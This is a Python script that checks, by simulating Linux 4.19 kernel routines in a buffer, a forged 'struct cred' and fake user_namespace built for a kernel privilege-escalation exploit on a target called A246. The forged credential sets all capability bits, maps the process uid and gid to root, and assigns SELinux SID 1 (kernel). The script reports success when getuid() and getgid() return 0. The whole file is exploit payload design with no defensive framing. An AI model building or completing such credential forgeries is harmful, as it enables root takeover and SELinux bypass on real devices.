#!/usr/bin/env python3
# 用 4.19 内核逻辑验证 A246 的自造 cred + user_namespace 布局
BASE = 0xffff000000000000
BUF  = BASE + 0x3c60
buf  = bytearray(0x200)
def put(a, v, n=8):   # a 是绝对地址
    off = a - BUF
    for i in range(n): buf[off+i] = (v >> (8*i)) & 0xff
def get(a, n=8):
    off = a - BUF
    return int.from_bytes(bytes(buf[off:off+n]), 'little')

# ---- 与 do_credstamp 完全一致的构造 ----
put(BUF+0x00, 0x400, 4)                                    # cred.usage
put(BUF+0x30, 0x3ffffffffff)                               # cap_permitted
put(BUF+0x38, 0x3ffffffffff)                               # cap_effective
put(BUF+0x40, 0x3ffffffffff)                               # cap_bset
put(BUF+0x68, BUF+0x88)                                    # cred.user_ns
put(BUF+0x78, BUF+0x80)                                    # cred.security
put(BUF+0x80, 1, 4); put(BUF+0x84, 1, 4)                   # blob osid/sid
ns = BUF + 0x88
put(ns+0x00, 1, 4); put(ns+0x04, 0, 4); put(ns+0x08, 0, 4); put(ns+0x0c, 1, 4)   # uid_map
put(ns+0x40, 1, 4); put(ns+0x44, 0, 4); put(ns+0x48, 0, 4); put(ns+0x4c, 1, 4)   # gid_map

# ---- 4.19: struct uid_gid_map / map_id_up_base / from_kuid_munged ----
def map_id_up_base(extents, map, uid):
    for i in range(extents):
        e = map + 4 + i*12           # nr_extents(4) 后是 extent[]
        first, lower_first, count = get(e,4), get(e+4,4), get(e+8,4)
        if uid >= lower_first and (uid - lower_first) < count:
            return (uid - lower_first + first) & 0xffffffff
    return 0xffffffff

def map_id_up(map, uid):
    n = get(map, 4)
    if n <= 5:
        return map_id_up_base(n, map, uid)
    raise SystemExit("nr_extents>5（本设计不用）")

def from_kuid(ns_addr, kuid):
    return map_id_up(ns_addr + 0x00, kuid)     # uid_map 在 user_namespace+0

def from_kgid(ns_addr, kgid):
    return map_id_up(ns_addr + 0x40, kgid)     # gid_map 在 +0x40

ns_addr = get(BUF+0x68)
uid   = get(BUF+0x04, 4)
euid  = get(BUF+0x14, 4)
fsuid = get(BUF+0x1c, 4)
print("cred.user_ns = %#x  (期望 %#x)" % (ns_addr, BUF+0x88))
print("cred.uid=%d euid=%d fsuid=%d" % (uid, euid, fsuid))
print("from_kuid(ns, cred.uid) = %d  ⇒ getuid() 期望 0" % from_kuid(ns_addr, uid))
print("from_kuid(ns, 2000)     = %d  （非映射 uid 应回落 overflowuid）" % from_kuid(ns_addr, 2000))
print("from_kgid(ns, 0)        = %d  ⇒ getgid() 期望 0" % from_kgid(ns_addr, 0))
print("cred.security = %#x -> sid=%d (SECINITSID_KERNEL=1)" % (get(BUF+0x78), get(get(BUF+0x78)+4,4)))
ok = (from_kuid(ns_addr, uid) == 0 and from_kgid(ns_addr, 0) == 0 and get(get(BUF+0x78)+4,4) == 1)
print("判定:", "✅ 布局成立（getuid()==0 / getgid()==0 / sid=1）" if ok else "❌ 布局有问题")
